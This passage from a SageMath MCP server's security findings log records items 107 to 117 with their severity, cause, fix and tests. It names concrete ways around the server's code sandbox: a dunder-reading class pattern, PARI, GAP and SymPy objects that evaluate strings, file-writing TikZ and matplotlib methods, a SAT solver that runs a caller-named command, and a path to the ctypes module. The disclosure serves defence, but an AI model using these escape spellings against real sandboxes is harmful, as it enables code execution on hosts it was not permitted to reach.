
The SSE transport builds its guard by hand (item 87) and passed it no host
lists, so `FASTMCP_HTTP_ALLOWED_HOSTS` was also ignored there.

### Why high

The same harm as item 82, on the configuration this project recommends most:
a page the user visits evaluates arbitrary Sage and reads the result. Running
locally with no authentication is a supported posture, so there is nothing
behind this check. Browsers' own local-network restrictions vary, and the
server cannot rely on them.

### The fix

The transports run fastmcp's strict mode (`host_origin_protection=True`, and
`mode="strict"` in the SSE guard, which now reads fastmcp's host and origin
settings). Strict still answers `localhost`, `127.0.0.1`, `::1` and the address
the connection arrived on, so a local client, a client using the pod IP and
Kubernetes' probes are unaffected. A deployment reached by a DNS name must list
it in `FASTMCP_HTTP_ALLOWED_HOSTS`. The Helm chart sets that variable to its
service's DNS names and, when its ingress is enabled, the ingress hosts. An
operator's own value replaces the chart's list.

This breaks any HTTP deployment reached by a name that is not listed. Such a
deployment now gets 421 instead of an answer. The changelog says so.

Found by an automated review (Codex, PR #324). The PR's test exercised a
hand-built Starlette app, not this server's, and its chart change left the
chart's own ingress refused. Both are fixed here.

### How to verify

- `tests/test_auth.py`: `test_a_rebinding_page_is_refused_in_a_container` runs
  each transport's app as `main()` builds it, with the connection arriving on a
  container address, and checks that a foreign `Host` gets 421, a foreign
  `Origin` 403, and `localhost`, `127.0.0.1` and the container address 200.
  `test_auto_mode_is_the_hole_this_closes` gets 200 from the same request under
  auto. `test_listed_hosts_are_accepted` covers the allowlist on both guard
  paths. The first and third fail on `main`. The second passes on both, by
  design.
- `tests/test_helm_chart.py`: the chart's service names, the ingress hosts and
  the operator's override.
- The table above, from a live server in the container before and after.

### Status

Fixed 2026-11-28.

## 108. Every repeated start issued another live workspace handle — low — DONE

### What was wrong

`start_sage_session` minted a new handle every time it was called, including
for a workspace that already existed. Each handle went into the manager's alias
table and stayed valid until the workspace was stopped or culled. Culling
needs the workspace to sit idle, and any evaluation resets that clock. Nothing
else removed a handle.

Measured on `main` (84b37eb) with the pure-Python worker: 20,001 calls of
`start_sage_session("work")` from one client left 20,001 entries in the table,
all pointing at the same workspace and all accepted as its handle. `tracemalloc`
put the cost at about 157 bytes per call, held by the server process.

It affected stdio, which scopes every call to the process, and HTTP clients on
the 2025-11-25 protocol or older, which keep one scope per transport session.
Over HTTP on the 2026-07-28 protocol, `client_scope` mints a fresh scope for
each start, so every start creates a new workspace. Admission against
`max_sessions` bounds those, and culling drops their handles.

### Why low

Only a client that can already reach the server can make the calls: local by
default, or one holding the bearer token. Every handle is returned to the
caller who started the workspace and opens only that workspace, so nothing
reaches another client. What it costs is memory in the server process, shared
by every client, at a rate of one table entry per call: about 157 bytes each,
so a gigabyte takes around 6.8 million calls.

### The fix

`mint_workspace_token` returns the handle already pointing at the key, if
there is one, and mints only when there is none. A live workspace therefore has
exactly one handle, and the table holds at most one entry per live workspace,
which `max_sessions` bounds. Stopping the workspace still revokes its handle,
and the next start mints a new one. Nothing could be revoked by starting again
before either: an older handle stayed valid regardless.

Found by an automated review (Codex, PR #328).

### How to verify

`tests/test_workspace_handles.py::test_repeated_start_keeps_one_handle_per_workspace`
starts one workspace 51 times and checks that the same handle comes back each
time and that the table holds one entry. It then checks that a second
workspace gets a different handle, that stopping the first revokes its handle,
and that starting it again issues a new one. Against `main` it fails at the
second start, which returns a different handle.

### Status

Fixed 2026-11-29.

## 109. A stopped workspace could leave its Sage worker running — medium — DONE

### What was wrong

Stopping a workspace removes its session from the manager and shuts its worker
down. Two paths let a worker start anyway, after the stop, on a session the
manager no longer held:

- **A stop during the launch.** `SageSession.shutdown` found no process while
  `_launch_worker` was still awaiting the spawn, and returned. The spawn then
  finished, and `start_sage_session` returned a handle to a workspace that no
  longer existed. `ensure_started` would also relaunch a stopped session for any
  late caller.
- **A stop during a restart.** `cancel_sage_session` and a timeout restart the
  worker: kill the old one, launch a new one. A stop that landed in between
  shut down nothing, and the restart launched the new worker regardless.

A worker started this way was outside `max_sessions`, which counts the
manager's sessions, outside idle culling, which walks them, and outside the
manager's shutdown. It ran until the server exited.

Measured on 2026-12-07 against `main` (c9074c8) with real Sage 10.10 in the
`sage-mcp` container, `max_sessions=2` and no warm pool:

```
                                                      main                      fixed
cancel_sage_session + stop_sage_session, concurrent   4 workers left of 4       0
start_sage_session, stopped once registered           6 workers left of 6,      0, each start refused
                                                      each start got a handle
sessions the manager held afterwards                  0                         0
workers left after manager.shutdown() and gc          all                       0
```

An idle worker holds about 163 MiB resident.

Three related races went with it:

- Cancelling an `evaluate_sage` call restarted whatever its workspace key named
  by then. If the workspace had been stopped and started again meanwhile, the
  cancel wiped the new one's variables.
- A call holding a handle resolved it before waiting for the manager's lock. If
  the owner stopped the workspace meanwhile, the call re-created it in the
  owner's scope after the handle had been revoked.
- The manager's shutdown left the handle table filled.

### Why medium

Only a client that can already reach the server can do it: local by default,
or one holding the bearer token. It reaches no other client's state. But the
cancel-and-stop pair is two ordinary tool calls, sent concurrently, and on real
Sage it left a worker every time. Each one costs about 163 MiB and escapes
`max_sessions`, the setting an operator uses to bound exactly that memory. A
few hundred pairs exhaust a typical host, and every client of the server loses
it. Item 108 (low) cost 157 bytes per call; this costs a whole Sage process per
pair.

### The fix

- `shutdown` and `_restart_worker` take the session's startup lock, as
  `ensure_started` does. A stop that lands during a launch waits for it and
  reaps the worker it started. A restart launches nothing once the session is
  stopped. `ensure_started` refuses a stopped session: "The workspace was shut
  down before its worker started. Call again to start a new one."
- `SageSessionManager.get` refuses to return a session that the manager
  dropped while it was starting, so no handle is issued for it.
- `evaluate_sage` cancels the session object it ran on, not whatever its key
  names when the cancel arrives.
- `stop` resolves a handle under the manager's lock. `get`, `reset`, `cancel`
  and `interrupt` check a handle again under the lock and refuse one that was
  revoked while they waited. The manager's shutdown clears the handle table.

The two session locks cannot deadlock. `evaluate` calls `ensure_started`
before it takes its own lock. The only path that holds that lock and then takes
the startup lock is a timeout's restart, and nothing takes them the other way
round.

Found by an automated review (Codex, PR #339). Its code was right. Its tests
injected delays to open the windows. The two tests below open them without
any, and the measurements above come from real Sage. Corrected here: one
handle check instead of three copies, the comments the PR deleted, and a
refusal message that does not speak of a computation when none was running.

### How to verify

- `tests/test_workspace_handles.py`:
  `test_a_cancel_racing_a_stop_leaves_no_untracked_worker` and
  `test_a_stop_during_launch_leaves_no_untracked_worker` race the real calls,
  with no injected delay, and check that no worker survives the stop. Both
  fail on `main`. The PR's own tests cover the related races:
  `test_stopping_during_startup_does_not_issue_a_handle`,
  `test_cancelling_old_call_does_not_reset_replacement`,
  `test_revoked_handle_cannot_reopen_while_waiting_for_manager`,
  `test_handle_must_match_requested_key` and
  `test_removed_session_is_not_returned_after_startup`.
- `tests/test_session.py`: `test_shutdown_blocks_pending_start` and
  `test_shutdown_during_restart_does_not_launch_worker`.
- `tests/test_integration.py`:
  `test_a_cancel_racing_a_stop_leaves_no_sage_worker_behind` is the first row
  of the table on real Sage, and fails on `main`.
  `test_cancelled_old_call_preserves_replacement_and_metrics` is the cancel
  race on real Sage.

### Status

Fixed 2026-12-07 (PR #339).

## 110. On Python 3.13 and later, two builtins the allowlist lacks were readable — low — DONE

### What was wrong

Caller code may read a name the allowlist offers, or a name it binds itself.
`_bound_names` does not ask whether a binding runs, so a name bound in
`if False:` counts as the caller's. Every name that is live in the worker but
not offered is therefore withheld: the worker snapshots them at startup and at
every reseal, and the validator refuses to read a withheld name whatever the
code binds (item 37).

The snapshot was taken over the keys of the namespace dict. Builtins live one
level down, in `ns["__builtins__"]`, so a builtin the allowlist did not name was
neither offered nor withheld. The allowlist is generated in the SageMath 10.10
image, on Python 3.12. Python 3.13 added two builtins it does not name, and on
3.13 and 3.14

```python
if False:
    _IncompleteInputError = 1
_IncompleteInputError                    # -> <class '_IncompleteInputError'>
```

returned the real class, and the same for `PythonFinalizationError`. Read
directly, without the binding, both were refused.

Item 37 named this sequence for SageMath: an upgrade landing before the
allowlist is regenerated. A Python upgrade is the same sequence one level down.

Measured with the pure-Python worker on 3.12.16, 3.13.18 and 3.14.4, and on
real SageMath 11.0.rc0 (Python 3.14.4) with `main`'s artifacts: both accepted
on 3.13 and 3.14, nothing on 3.12. Namespace names were already safe. On
SageMath 11.0.rc0 the 25 names its namespace adds to 10.10's were all withheld,
and so was the pure-Python worker's `fma` on 3.13.

It affected a worker on Python 3.13 or later. The published images and the
`uvx` launchers run 3.12 and were not affected. An install into a 3.13 or 3.14
environment was, and SageMath 11.0, which moves to Python 3.14, would have
been. CI's Sage lanes run 3.12, so the integration test that compares the
allowlist with the live namespace never saw either name.

### Why low

Both objects are exception classes: `_IncompleteInputError` is the
`SyntaxError` subclass the REPL raises for unfinished input, and
`PythonFinalizationError` a `RuntimeError` subclass. Their non-dunder
attributes are what every exception has, and dunder access stays refused.
Nothing they reach is not already offered. The finding is the invariant: a
builtin that a later Python adds would have been reachable the same way until
the allowlist was regenerated on that Python.

### The fix

- `_withheld_names` covers the builtins as well as the namespace's own keys,
  leaving dunders to the rules that already refuse them. The reseal takes its
  snapshot through the same function, so it cannot drift from the startup one.
- `_restricted_builtins` drops private builtins: a single leading underscore,
  not a dunder. The allowlist generator skips leading underscores, so no
  regeneration would ever offer one, and withholding alone would leave
  `_IncompleteInputError` live for good. Dunders stay, because Sage needs
  `__import__` (item 18) and `class` needs `__build_class__`.

`PythonFinalizationError` is now withheld and `_IncompleteInputError` is gone.
On 3.12 neither change removes or withholds anything.

Found by the SageMath 11.0.rc0 trial (2026-12-07):
`test_the_caller_allowlist_matches_this_sage` named `_IncompleteInputError` as
live, off the allowlist and not a dunder.

### How to verify

- `tests/test_security_bypass.py`:
  - `test_a_builtin_off_the_allowlist_is_withheld` adds a stand-in builtin,
    then reads it after binding it in dead code. It fails on `main` on every
    Python.
  - `test_a_reseal_keeps_withholding_the_builtins` checks that the snapshot
    still covers it after a reseal.
  - `test_every_live_builtin_is_offered_or_withheld` checks the real
    interpreter. It fails on `main` under 3.13 and 3.14, which CI's unit jobs
    run.
  - `test_restricted_builtins_exclude_private_ones` checks that a private
    builtin is dropped and `__build_class__` kept.
- On SageMath 11.0.rc0, `main` returns both classes from the dead-branch
  spelling. With the fix, `PythonFinalizationError` is refused as "not a name
  this server offers", `_IncompleteInputError` fails with a `NameError`, and
  `factor(2^64 + 1)` still gives `274177 * 67280421310721`.

### Status

Fixed 2026-12-08 (PR #351).

## 111. The server asked PyPI for FastMCP's newest version at startup — low — DONE

### What was wrong

`PRIVACY.md` says the server contains no update checks and makes no outbound
network connections; the Claude plugin's README says it opens no network
connections. FastMCP, the framework the server is built on, shows a banner when
a server starts, on stdio and HTTP alike, and the banner first calls
`check_for_newer_version()`. Unless FastMCP's `check_for_updates` setting is
`"off"` (its default is `"stable"`), that fetches
`https://pypi.org/pypi/fastmcp/json`, at most once every 12 hours, and writes
the answer to `version_cache.json` under FastMCP's data directory
(`~/.local/share/fastmcp` on Linux).

`main()` never set it. FastMCP 4.0.8, the oldest version the package allows,
already had the check, and 0.9.5, the first release with `PRIVACY.md`, locked
4.1.0, so the statement was untrue from the day it was written, on every
install route: the images, `uvx`, pip, conda-forge and the desktop bundle.

Found 2026-12-09 while checking the 0.13.0 conda-forge package: the server's
log showed `HTTP Request: GET https://pypi.org/pypi/fastmcp/json`.

### Why low

The request carries nothing of the user's: no code, no results, no session
data. PyPI learns the address the server runs from and when it started, and
the cache file holds only FastMCP's latest version number. The finding is a
published privacy statement that was not true.

### The fix

`main()` sets FastMCP's `check_for_updates` to `"off"` before the server
starts. It is set in code rather than through the environment, so a
`FASTMCP_CHECK_FOR_UPDATES` left in a user's shell cannot turn the check back
on. The banner itself is unchanged. `PRIVACY.md` now names the check and says
that releases up to 0.13.0 left it on.

### How to verify

- `tests/test_server.py::test_main_switches_off_fastmcp_update_check` runs
  `main()` with `check_for_updates` set to `"stable"`, lets the real FastMCP
  banner run where `mcp.run` would have, and fails if FastMCP asks PyPI for a
  version. It fails on `main`.
- On conda-forge's SageMath 10.10 (Python 3.12.16, FastMCP 4.2.7), started
  unactivated over stdio: the released 0.13.0 package logged one request to
  `pypi.org/pypi/fastmcp/json` and wrote `version_cache.json`; with the fix
  there was no request and no file. Both passed the same probe: 40 tools,
  `factor`, `integrate_expression`, state kept across calls,
  `next_prime(10^30)`, and `import os` refused.

### Status

Fixed 2026-12-09.

## 112. Offered methods handed caller code the objects of other interpreters — critical — DONE

### What was wrong

The allowlist decides which *names* caller code may read, and the attribute
rules decide which attribute *names* it may write. Neither looks at what a
method returns, and several offered methods return an object that belongs to
another interpreter rather than a Sage value:

| Spelling | Returns |
|----------|---------|
| `E.pari_curve()`, `K.pari_nf()`, `K.pari_bnf()`, `pari_gen` | a PARI `Gen` (cypari2) |
| `G.gap()`, `G._libgap_()`, `x._gap_()` | a libgap `GapElement` |
| `x._maxima_()`, `x._singular_()`, `x._giac_()`, `x.maxima_methods()` | a Sage interface element |
| `x._sympy_()` | a SymPy expression |

Each of those objects is a door into its interpreter, and every door was open:

- **PARI.** A `Gen`'s methods are GP functions. On real SageMath 10.10 one of
  them expanded environment variables and returned the worker's `$HOME`; a
  plotting method tried to write `pari.ps` to the working directory (it failed
  only because that directory was not writable). And a Python string meeting a
  `Gen` in arithmetic or a comparison is parsed as GP source: on `main`,
  `E.pari_curve() + 'x'` ended in a `PariError` raised by GP's own evaluator.
- **GAP.** `GapElement.__getattr__` resolves an attribute name by passing it to
  `gap_eval`, so any GAP global function is a method of every GAP object
  (`G.gap().Order()` returned 6 on `main`), and `hasattr(G.gap(), "...")` —
  `hasattr` is offered — hands GAP a string to evaluate. GAP's library includes
  the process functions item 51 removed `libgap` for.
- **Interfaces.** An interface element evaluates a string operand in its
  program, the item 47/53 capability; Maxima's `system()` is a shell.
- **SymPy.** SymPy converts a string argument with `sympify`, which SymPy
  documents as `eval`. On `main`, `x._sympy_().subs('x', 'y')` returned `y`.

The worker was also started with a copy of the server's whole environment,
minus the HTTP bearer token, so whatever the client's shell held — an API key, a
cloud credential — was in the process the PARI method read from.

Two further spellings reached the same objects past every attribute rule:
`attrcall('pari_curve')(E)` (the screened `attrcall` checked the name, not the
object) and `"{0.Order}".format(G.gap())`, which reads an attribute named in a
runtime string. And `libgiac` — Giac's own evaluator, a lazy import of the
optional `sagemath_giac` package — was on the allowlist: it does not resolve in
the images this project builds, but a Sage with that package installed would
have offered it live.

Found 2026-12-09 while measuring which refusals could be relaxed: checking
whether a returned object's methods were safe to leave unconstrained showed
they were not. Present in every release to date, 0.13.0 included.

### Why critical

Each capability above is the one items 47, 51 and 53 were rated critical for,
reached through a method instead of a name. The environment read and the GP
evaluation of a caller's string were demonstrated on real Sage; the step from a
GAP, interface or SymPy evaluation to a shell was deliberately **not** run —
it is the documented behaviour of each interpreter, and the record does not
need another working payload.

### The fix

A runtime boundary, because the type is only known at runtime
(`src/sagemath_mcp/boundary.py`). After validation the worker rewrites the tree
it is about to compile — caller code, the specialised tools' generated code, and
each tool fragment evaluated by a template's `sage_eval` — so that:

- every value a call, attribute read, subscript, `for` loop, comprehension or
  `match` subject produces passes through `hold`. An object of PARI, GAP, an
  interface, ECL or SymPy becomes an `InterpreterView`: it prints exactly as the
  object does (`G.gap()` still shows `Sym( [ 1 .. 3 ] )`, so SageMath's own
  display examples keep working) and refuses every other use with advice naming
  the Sage method that does the same. The view keeps only the text, not a
  reference. A builtin container holding such an object is refused;
- an attribute read refuses an interpreter object, a view or an interpreter
  class as its object, and the offered `hasattr` and `attrcall` do the same;
- a method referenced rather than called (`map(type(E).pari_curve, curves)`,
  where the call happens inside `map`) is wrapped so that what it returns is
  held too. A module's function is not: none hands back such an object, and
  code compares them by identity;
- a format string whose field reads an attribute is refused where `.format` or
  `.format_map` is read. Indexing fields, format specs and f-strings are not.

Interpreter classes are matched by module and name anywhere in a value's MRO,
so the table needs no import and covers subclasses. The guards are bound under
names that are not identifiers (`sagemcp.hold`), which no caller spelling, `var()`
or ring generator can rebind, and only in the builtins caller code and templates
run with — not the process's own, which the allowlist generator enumerates.

Two more layers, for anything that gets past the boundary: every worker switches
PARI to its `secure` mode, which refuses `system()`, `extern()`, `install()`,
file writes and path changes and which library mode cannot switch back off; and
the worker is started with the variables that run Python and Sage (`PATH`,
`HOME`, locale, temporary directories, interpreter and library paths, `SAGE_*`
and the rest of what `sage.env` reads, the `SAGEMATH_MCP_SECURITY_*` overrides)
and nothing else. `libgiac` joins `DANGEROUS_BARE_NAMES`.

What is not closed: an interpreter object that reaches caller code inside a
container that is not a builtin one, or through a callback parameter, is not
held until it is used in a way the guards see, and arithmetic on it is not
guarded. No offered method is known to return one; PARI's secure mode and the
empty environment are the backstop. The durable answer to "a library linked into
the worker can run a program" is confinement below Python — no `execve`, a
read-only filesystem view — which is the container's job today (USAGE.md,
"Container hardening").

Cost: library-bound work is unchanged; Python-level loops pay one or two extra
function calls per call or attribute read — 10^5 `enumerate` steps took 35 ms
against 14 ms before, a 120x120 rank 2.1 ms against 1.9 ms.

### How to verify

- `tests/test_boundary.py` exercises every guard with stand-in classes carrying
  the real module and class names, including the referenced-method route and a
  container hiding its contents behind its own `__iter__`.
- `tests/test_sage_worker.py` runs them through the worker: display, refusal,
  `hasattr`, `attrcall`, generated code, the guarded `sage_eval`, secure mode.
- `tests/test_integration.py::test_objects_of_another_interpreter_are_shown_and_nothing_more`
  runs ten doors on real Sage with inert arguments; against `main`, eight
  return a value and two end in a `PariError` raised by GP's evaluator.
  `test_the_mathematics_behind_those_objects_still_works` is the counterweight:
  conductors, class numbers, group orders, `enumerate`, `sorted(key=...)`,
  `map(R.gen, ...)`, a referenced method, `attrcall`, f-strings and `match` all
  still answer, and `verify_claim` still decides `sqrt(2) != 3/2` exactly (its
  `op is operator.ne` is why a module's functions are not wrapped).
  `test_a_tool_fragment_cannot_reach_into_an_interpreter_object` covers the
  specialised tools, `test_the_worker_does_not_carry_the_servers_secrets` reads
  the worker's `/proc/<pid>/environ` from outside, and
  `test_the_worker_switches_pari_to_secure_mode_on_real_sage` checks secure mode
  survives a reset.
- `tests/test_session.py::test_the_worker_inherits_only_what_sage_needs`.

### Status

Fixed 2026-12-09.

## 113. A class pattern read attributes past every attribute rule — critical — DONE

### What was wrong

`case Point(x=a)` binds `getattr(subject, "x")` to `a`. The validator's
attribute rules — the dunder rule, the forbidden attribute names, the call-only
`latex`, and item 112's runtime guards — all judge `ast.Attribute`, and a class
pattern never produces one: its names are strings in `MatchClass.kwd_attrs`. So
`match 1: case object(__class__=c)` was accepted and bound `int` to `c`, and a
pattern's sub-patterns read further attributes of what the outer one bound. The
dunder rule is what stands between caller code and the classic
`__class__`/`__subclasses__` traversal.

Found 2026-12-09 while writing item 112's guards, by asking which syntax reads
an attribute without an `ast.Attribute`. The validator accepted the dunder
pattern on `main`, and real Sage ran `case object(real=r)`. Present since
pattern matching existed in the supported Pythons, every release to date.

### Why critical

It defeats the rule that blocks dunder traversal, the most general escape there
is from a Python sandbox. The traversal itself was not run.

### The fix

A fifteenth node rule, `_refuse_class_pattern_attributes`: a class pattern with
keyword sub-patterns is refused, with advice to match the class and then read
the attribute in ordinary code, where every rule applies. Positional
sub-patterns read the names in the subject class's `__match_args__`, which caller
code cannot set (a dunder), and `case int():`, `case str(s):`, sequence and
mapping patterns read no attribute, so they stay. No example in SageMath's
doctests uses a class pattern with keywords, so the rule costs the corpus nothing.

### How to verify

`tests/test_security_bypass.py::test_a_class_pattern_cannot_read_attributes`
(fails on `main`) and `test_class_patterns_that_read_no_attribute_still_match`;
on real Sage, the last of item 112's integration doors.

### Status

Fixed 2026-12-09.

## 114. Objects and methods wrote files wherever caller code told them to — critical — DONE

### What was wrong

The attribute rules refuse the methods that write files by name: the
forbidden prefixes `save`, `dump`, `export` and `write`, and a short list of
exact names. Two offered methods return an object whose file-writing methods
carry none of those names:

| Spelling | Returns | Writes through |
|----------|---------|----------------|
| `G.tikz()` on a graph, and `.tikz()` on posets, polyhedra, word paths and Knutson–Tao puzzles | `sage.misc.latex_standalone.TikzPicture` | `tex(filename)` writes the document; `pdf`, `png`, `svg` and `dvi` run the TeX toolchain and write its output, and `view=True` opens a viewer |
| `plot(...).matplotlib()` | a matplotlib `Figure` | `fig.canvas.print_figure(filename)` writes the image |

`t.save(...)` and `fig.savefig(...)` were refused, so the obvious spellings
failed and the others did not. Neither object belongs to another interpreter,
so item 112's runtime boundary did not hold it either.

A third route, `ndarray.tofile(path)` on what `.numpy()` returns, wrote nothing,
but only by accident: numpy's C code looks `open` up in the calling frame's
builtins, which the worker strips, and fails with a `SystemError`. A numpy that
called `io.open` instead would have written the file.

Found 2026-12-14 while scoping the `latex` options refusal bucket: the preamble
setters are inert only if nothing can compile LaTeX, and asking what could
found `TikzPicture`. Verified on real SageMath 10.10 through the worker, with
every path inside a fresh temporary directory: `t.tex(path)` wrote 4,950 bytes;
`t.pdf(path, view=False)` stopped only at "pdflatex is not available", because
the image has no TeX; `fig.canvas.print_figure(path)` wrote a 14,692-byte PNG;
`a.tofile(path)` raised the `SystemError`. Present in every release to date.

### Why critical

It is a write to any path the worker's user can write, and part of the text is
the caller's (vertex labels reach the TikZ source). On a local install that
user is the person running the client: overwriting a file that is executed
later, such as a `.pth` file in site-packages or a shell startup file, is a
route to running code. That was not demonstrated. In the container image the
damage stays inside the container.

### The fix

- `Standalone` (the base of `TikzPicture`) and matplotlib's `FigureCanvasBase`
  join `INTERPRETER_CLASSES`, under kinds of their own ("LaTeX document",
  "matplotlib canvas") with their own reason and advice. A `TikzPicture` is
  shown as its LaTeX source, as before, and nothing else of it is handed out.
  The `Figure` is not held: the plot tools build one and render it through
  guarded code, and its own `savefig` is refused by name.
- `tofile` joins `forbidden_attribute_names`, so the numpy route is shut on
  purpose rather than by accident. No mathematics is called `tofile`.
- A held LaTeX document keeps its full text for `str()` and `print()`. Sage's
  `Standalone._repr_` shows only the first and last ten lines of a long
  document, and the nodes and edges are the middle; on `main`, `print(t)` gave
  the whole of it, and the first version of this fix lost that (found in
  review). Other kinds print as they are shown, as before.
- After review found `G.graphviz_to_file_named(path)`, a static sweep of Sage's
  source for public methods that pass a parameter to `open(..., "w")` under a
  name no rule covers found five more. `graphviz_to_file_named`, `latex_file`
  and `metapost` (crystals), `qmu_save` (`ClusterQuiver`) and `render_dimacs`
  (SAT solvers; the solver object itself is item 116) each wrote a file into a
  temporary directory on 10.10, through the worker (16 to 2,162 bytes); `render` (`GroebnerFan`, `file=`) needs Gfan
  and is refused on its source. All six join `forbidden_attribute_names`, at a
  cost of six of SageMath's doctests. The sweep sees only a direct `open` of a
  parameter: a method that writes through a helper or another program is not
  in it.
- `Animation.apng` opens one too. The first version of this item left it
  alone because the bare `animate` is scrubbed, but a word path's `.animate()`
  returns an `Animation` (found in the third review): `apng(savefile=path)`
  wrote 26,128 bytes into a temporary directory, and `gif` and `ffmpeg` run
  external encoders. `sage.plot.animate.Animation` is held like `Standalone`,
  under a kind of its own.
- `test_every_held_class_exists_in_this_runtime`: the boundary matches classes
  by module and name, so an upstream rename would turn a hold off without a
  sound. Every entry must resolve in the installed runtime unless its whole
  package is absent. It found item 115 on its first run.

The holds act at runtime and the corpus sweep judges source text, so they
change no verdict, and no doctest calls `tofile`. The six named writers move
six examples to "Call to forbidden attribute", which moves the fingerprint on
purpose.

### How to verify

`tests/test_boundary.py`, the item 114 section (14 tests fail on `main`);
`tests/test_security.py::test_numpy_tofile_is_refused_by_name` and
`test_methods_that_write_a_named_file_are_refused` (fail on `main`); on real
Sage, `tests/test_integration.py::
test_objects_that_write_files_write_nothing` (fails on `main`; asserts the
target directory stays empty, not only the refusal),
`test_what_those_objects_show_still_works` (the TikZ source, a figure, numpy and
`plot_expression` still work) and `test_every_held_class_exists_in_this_runtime`.

### What this does not cover

The class is "a method that writes a file, on an object no table holds, under
a name no rule knows". This item shuts the three members found; it does not
prove there are no others. The backstop for writes stays where item 112 left
it: OS-level confinement, which the container image provides and a local
install does not.

Two things surfaced on passagemath and are left open here. Its `Graph.tikz()`
and `Poset.tikz()` default to `dot2tex`, which runs Graphviz's `dot` on the
graph where it is installed: an external program started from caller code,
before any object is returned for the boundary to hold. Where `dot` is absent,
`dot2tex` calls `sys.exit(1)`, and the `SystemExit` ends the worker, discarding
the session's variables. The tests pin `format='tkz_graph'`, the path
monolithic Sage takes.

### Status

Fixed 2026-12-15.

## 115. Item 112's table named the Maxima wrapper under the wrong module — low — DONE

### What was wrong

Item 112 listed `x.maxima_methods()` among the doors it closed, and its table
held `("sage.interfaces.maxima_abstract", "MaximaWrapper")`. No such class lives
there: on SageMath 10.10 it is `sage.symbolic.maxima_wrapper.MaximaWrapper`,
whose only base is `SageObject`. The entry matched nothing, so
`x.maxima_methods()` handed caller code the live wrapper.

What the wrapper resolves is held anyway: each attribute returns a
`MaximaFunctionElementWrapper`, an `InterfaceFunctionElement`, which item 112's
table does name, so `(x^2 - 1).maxima_methods().factor()` was refused on
`main`. No route into Maxima through the wrapper was found or looked for
further; the entry was a layer that did nothing.

Found 2026-12-15 by item 114's new `test_every_held_class_exists_in_this_runtime`,
on its first run.

### Why low

A defence-in-depth entry that did not apply, with the objects behind it held
by another entry.

### The fix

The entry names `sage.symbolic.maxima_wrapper`. The existence test keeps every
entry honest from now on.

### How to verify

On real Sage, `type((x^2 - 1).maxima_methods())` is the view class (asserted in
`test_objects_of_another_interpreter_are_shown_and_nothing_more`), and
`test_every_held_class_exists_in_this_runtime` passes; in the unit suite,
`MaximaWrapper` is among the held stand-ins.

### Status

Fixed 2026-12-15.

## 116. An external SAT solver ran whatever program caller code named — critical — DONE

### What was wrong

`SAT` is offered, and `SAT(solver='kissat')` (or `glucose`, `rsat`, any
`DIMACS` subclass) returns a live `sage.sat.solvers.dimacs.DIMACS` object.
Its constructor takes `filename` and `command` and keeps both. Calling the
solver (`s()`) writes the problem to `filename`, through Sage's real `open`,
then formats `command`, splits it with `shlex.split` and hands it to
`subprocess.Popen`. So `SAT(solver='kissat', command=...)` followed by `s()`
started a program of the caller's choosing with arguments of the caller's
choosing. No validator rule reads keyword arguments, the `write` prefix only
sees `s.write` spelled in source, and the boundary held no solver class.
Item 114 refused `render_dimacs` and recorded the SAT route as covered; it
was not.

Reported 2026-12-15 by the fourth automated review of #362. Verified on real
SageMath 10.10 through the worker, harmlessly: `type(SAT(solver='kissat',
filename=path))` is `Kissat`, and `s.add_clause((1, 2)); s()` wrote the
16-byte DIMACS file at `path`, then tried to run `kissat -q path`, which the
image does not have. The `command` path was read from Sage's source, not
run. Present since `SAT` was allowlisted.

The fifth review found the same solver built where no guard runs: Sage's own
`F.solve(algorithm='sat', solver=SAT, s_solver='kissat', s_filename=...,
s_command=...)` on a Boolean polynomial system strips the `s_` prefixes,
builds the solver and calls it inside Sage. On 10.10 that wrote a 57-byte
problem file at the caller's path. A hold on what reaches caller code cannot
see it.

### Why critical

It runs an arbitrary program as the worker's user, which is everything the
validator exists to prevent.

### The fix

- At startup the worker replaces `DIMACS.__init__` with one that raises a
  `SecurityViolation` (`_refuse_external_sat_solvers`), so no external solver
  can be built, whether caller code asks or Sage's own `solve` does. Every
  DIMACS solver runs an external program by design; `SAT()` picks an
  in-process solver and `SAT(solver='LP')` is one (`SatLP`), and both keep
  working.
- `("sage.sat.solvers.dimacs", "DIMACS")` also joins `INTERPRETER_CLASSES`
  under the kind "external SAT solver", as a second layer.

Both act at runtime, so corpus verdicts do not move.

### How to verify

`tests/test_sage_worker.py::test_the_worker_refuses_to_build_an_external_sat_solver`
and `tests/test_boundary.py::test_an_external_sat_solver_runs_nothing` (fail on
`main`); on real Sage, the last two of item 114's `_FILE_WRITERS` doors, the
direct one and the `solve()` one (the directory stays empty), and the
in-process counterweight in `test_what_those_objects_show_still_works`.

### Status

Fixed 2026-12-15.

## 117. An array's ctypes interface handed caller code the ctypes module — critical — DONE

### What was wrong

`matrix(...).numpy()` is offered and returns a numpy array. Its `.ctypes`
attribute is numpy's ctypes interface (`numpy._core._internal._ctypes`), whose
constructor keeps the `ctypes` module as `self._ctypes`. So `a.ctypes._ctypes`
was the live `ctypes` module, and `a.ctypes.shape` a ctypes array. The validator
accepts each of those spellings: none is a dunder, and no attribute rule names
`ctypes`, `_ctypes` or `shape`. At runtime the boundary passed every module
through as an ordinary value: item 112 holds the objects of other interpreters
by class, and a module is not one.

Reported 2026-12-15 by the second automated review of #362, and kept out of it
as pre-existing. Verified on real SageMath 10.10 through the worker, harmlessly:
`repr(a.ctypes._ctypes)` was `<module 'ctypes' from
'/usr/lib/python3.12/ctypes/__init__.py'>`. Nothing was called on it. Present
since numpy arrays were reachable through `.numpy()`.

### Why critical

The ctypes module loads native libraries (`CDLL`) and reaches the interpreter
(`pythonapi`) and raw memory: arbitrary code in the worker, which is what the
validator exists to prevent. The route was not exercised beyond the repr.

### The fix

- Modules are held at the boundary. A module hands out whatever it imported, so
  one reaches caller code only when caller code is offered it anyway: Sage's
  own (`sage.*`: the catalogs such as `codes`, `designs` and `groups`, but not
  the root package, `sage.all` or a dangerous module, item 119), and `math` and
  `operator`, the two the allowlist generator vets (`_SAFE_MODULE_NAMES`). Any
  other module that a call, attribute read, subscript or loop produces becomes
  an `InterpreterView` of kind "module", and a container holding one is
  refused. Before choosing that set, every module reachable from an offered
  name was listed on 10.10, following module attributes and lazy imports. With
  the root package withheld there are 84: 62 of Sage's, `math`, `operator`, and
  20 that Sage's modules imported (`os`, `sys`, `re`, `shlex` and `copyreg`
  among them), which the rule now holds. The name
  is read from the module's own namespace through `ModuleType`'s descriptor, so
  a module subclass cannot answer for it. The server's generated code reaches
  modules only through `import` statements and `sage.all`, so the tools are
  untouched.
- numpy's interface class and the six exported ctypes base classes
  (`_SimpleCData`, `Array`, `Structure`, `Union`, `_Pointer`, `CFuncPtr`; their
